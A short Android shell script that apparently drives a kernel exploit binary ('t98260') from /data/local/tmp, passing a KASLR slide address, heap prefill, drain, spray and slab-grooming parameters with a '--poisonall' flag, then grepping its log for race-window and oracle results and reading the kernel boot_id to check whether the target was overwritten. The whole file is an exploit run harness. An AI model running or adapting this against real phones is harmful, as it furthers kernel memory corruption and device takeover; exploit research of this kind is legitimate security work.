#!/system/bin/sh
cd /data/local/tmp
echo "=== drain 15000"
timeout 150 ./t98260 --slide 0x2738880000 --target bootid --prefill 14000 --drain 15000 \
    --pushers 90 --msf-pre 3000 --msf-slabs 300 --msf-stages 8 --msf-stage-ms 25 \
    --spray 4000 --poisonall --rounds 1 > /data/local/tmp/d.log 2>&1
echo "rc=$?"
grep -E "drain pool|msf socks|window|reaped|oracle" /data/local/tmp/d.log | tail -6
tail -2 /data/local/tmp/d.log
echo "boot_id: $(cat /proc/sys/kernel/random/boot_id)"
